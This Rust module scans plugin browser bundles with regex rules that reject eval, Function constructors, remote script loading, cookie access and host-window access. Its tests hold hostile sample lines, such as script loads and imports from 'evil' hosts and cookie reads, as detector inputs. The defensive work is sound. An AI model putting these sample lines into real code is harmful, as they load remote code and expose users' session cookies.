//! Static scan of a plugin's browser bundle (RFC §9, §12 "UI bundle scan").
//!
//! Third-party UI already runs in an opaque-origin iframe with a strict CSP, so
//! this scan is a second line: it refuses code that only makes sense when trying
//! to escape that sandbox (dynamic code, remote scripts, cookie access) and
//! flags patterns reviewers should look at (obfuscation helpers, network calls).
//!
//! It is a pattern scan, not a JS parser. Whole-line comments are skipped;
//! anything else that matches is reported, and authors restructure the code.

use crate::diag::Diagnostic;
use regex::Regex;
use std::sync::LazyLock;

/// File extensions that are scanned.
pub const SCANNED_EXTENSIONS: &[&str] = &[
    "js", "mjs", "cjs", "jsx", "ts", "tsx", "mts", "cts", "html", "htm", "svg", "vue", "svelte",
];

struct Rule {
    code: &'static str,
    error: bool,
    re: Regex,
    message: &'static str,
}

static RULES: LazyLock<Vec<Rule>> = LazyLock::new(|| {
    let r = |code, error, pat: &str, message| Rule {
        code,
        error,
        re: Regex::new(pat).unwrap(),
        message,
    };
    vec![
        r("bundle/eval", true, r"(?:^|[^\w$.])eval\s*[(),]", "eval is not allowed"),
        r("bundle/eval", true, r#"\[\s*['"`]eval['"`]\s*\]"#, "indirect eval (obj[\"eval\"]) is not allowed"),
        r("bundle/eval", true, r"\.\s*eval\s*\(", "indirect eval (x.eval(...)) is not allowed"),
        r("bundle/function-constructor", true, r"\bnew\s+Function\s*\(", "new Function() is not allowed"),
        r("bundle/function-constructor", true, r"(?:^|[^\w$.])Function\s*\(", "Function() constructor is not allowed"),
        r("bundle/function-constructor", true, r#"\.\s*constructor\s*\(\s*['"`]"#, "calling .constructor(\"code\") (Function constructor) is not allowed"),
        r("bundle/string-timer", true, r#"\bset(?:Timeout|Interval)\s*\(\s*['"`]"#, "setTimeout/setInterval with a code string is not allowed"),
        r("bundle/remote-script", true, r#"(?i)<script\b[^>]*\bsrc\s*=\s*['"]?\s*(?:https?:)?//"#, "remote <script src> is not allowed"),
        r("bundle/remote-script", true, r#"\bimport\s*\(\s*['"`]\s*(?:https?:)?//"#, "dynamic import of a remote URL is not allowed"),
        r("bundle/remote-script", true, r#"\b(?:from|import)\s*['"]\s*(?:https?:)?//"#, "static import of a remote URL is not allowed"),
        r("bundle/remote-script", true, r"\bimportScripts\s*\(", "importScripts() is not allowed"),
        r("bundle/remote-script", true, r#"createElement\s*\(\s*['"`]script['"`]"#, "creating <script> elements is not allowed"),
        r("bundle/remote-script", true, r#"(?i)\bsrc\s*=\s*['"]?\s*javascript:"#, "javascript: URLs are not allowed"),
        r("bundle/cookie", true, r"\bdocument\s*\.\s*cookie\b", "document.cookie access is not allowed"),
        r("bundle/cookie", true, r#"\bdocument\s*\[\s*['"`]cookie['"`]\s*\]"#, "document[\"cookie\"] access is not allowed"),
        r("bundle/cookie", true, r"\bcookieStore\b", "cookieStore access is not allowed"),
        r("bundle/parent-access", true, r"\b(?:window\s*\.\s*)?(?:parent|top|opener)\s*\.\s*(?:document|location|eval|localStorage|sessionStorage)\b", "reaching into the host window is not allowed; use ctx.remote"),
        r("bundle/obfuscation", false, r"\batob\s*\(", "atob(): check that decoded data is not code"),
        r("bundle/obfuscation", false, r"String\s*\.\s*fromCharCode\s*\(", "String.fromCharCode(): check for obfuscated strings"),
        r("bundle/obfuscation", false, r"(?:\\x[0-9a-fA-F]{2}){8,}", "long \\x escape run: check for obfuscated strings"),
        r("bundle/wasm", false, r"\bWebAssembly\s*\.\s*(?:instantiate|compile|Module)\b", "the client instantiates WebAssembly"),
        r("bundle/network", false, r"\b(?:fetch|XMLHttpRequest|WebSocket|EventSource|sendBeacon)\b\s*[\(.]", "network API in the client; the sandbox CSP blocks it (connect-src 'none'), use ctx.remote"),
    ]
});

/// Scan one file. `path` is used for diagnostics only.
pub fn scan_file(path: &str, content: &str) -> Vec<Diagnostic> {
    let mut d = Vec::new();
    let mut in_block_comment = false;
    for (i, line) in content.lines().enumerate() {
        let t = line.trim_start();
        if in_block_comment {
            if t.contains("*/") {
                in_block_comment = false;
            }
            continue;
        }
        if t.starts_with("//") {
            continue;
        }
        if t.starts_with("/*") && !t.contains("*/") {
            in_block_comment = true;
            continue;
        }
        if t.starts_with("/*") && t.trim_end().ends_with("*/") {
            continue;
        }
        for rule in RULES.iter() {
            if rule.re.is_match(line) {
                let diag = if rule.error {
                    Diagnostic::error(rule.code, rule.message)
                } else {
                    Diagnostic::warning(rule.code, rule.message)
                };
                d.push(diag.at(path, Some(i + 1)));
            }
        }
    }
    let warn_total = d.iter().filter(|x| !x.is_error()).count();
    if warn_total > 20 {
        // Keep the report readable on minified bundles.
        let mut kept = 0;
        d.retain(|x| {
            if x.is_error() {
                return true;
            }
            kept += 1;
            kept <= 20
        });
        d.push(
            Diagnostic::warning(
                "bundle/truncated",
                format!("{} more warnings in this file", warn_total - 20),
            )
            .at(path, None),
        );
    }
    d
}

pub fn is_scanned(path: &str) -> bool {
    path.rsplit_once('.')
        .map(|(_, ext)| SCANNED_EXTENSIONS.contains(&ext.to_ascii_lowercase().as_str()))
        .unwrap_or(false)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn codes(src: &str) -> Vec<&'static str> {
        scan_file("x.js", src)
            .into_iter()
            .filter(|d| d.is_error())
            .map(|d| d.code)
            .collect()
    }

    #[test]
    fn hostile_patterns() {
        for (src, code) in [
            ("eval(x)", "bundle/eval"),
            ("let y = (0, eval)(s)", "bundle/eval"),
            ("window['eval'](s)", "bundle/eval"),
            ("globalThis.eval(s)", "bundle/eval"),
            ("new Function('a', s)", "bundle/function-constructor"),
            (
                "const f = Function('return this')",
                "bundle/function-constructor",
            ),
            (
                "[].constructor.constructor('alert(1)')()",
                "bundle/function-constructor",
            ),
            ("setTimeout('alert(1)', 1)", "bundle/string-timer"),
            (
                "<script src=\"https://cdn.evil/x.js\"></script>",
                "bundle/remote-script",
            ),
            (
                "<script type=module src=//evil/x.js>",
                "bundle/remote-script",
            ),
            ("await import('https://evil/x.js')", "bundle/remote-script"),
            (
                "import x from \"https://evil/x.js\"",
                "bundle/remote-script",
            ),
            ("document.createElement('script')", "bundle/remote-script"),
            ("const c = document.cookie", "bundle/cookie"),
            ("document['cookie']", "bundle/cookie"),
            ("parent.document.body", "bundle/parent-access"),
        ] {
            assert!(codes(src).contains(&code), "{src} -> {:?}", codes(src));
        }
    }

    #[test]
    fn ordinary_code_passes() {
        let src = "
            import { definePlugin } from '@sealpilot/plugin-client';
            // eval( in a comment is fine
            /* new Function( too */
            const evaluate = (x) => x + 1;
            const r = evaluate(2);
            setTimeout(() => ctx.invalidate('k'), 100);
            obj.cookieJar = 1;
        ";
        assert_eq!(codes(src), Vec::<&str>::new());
    }
}
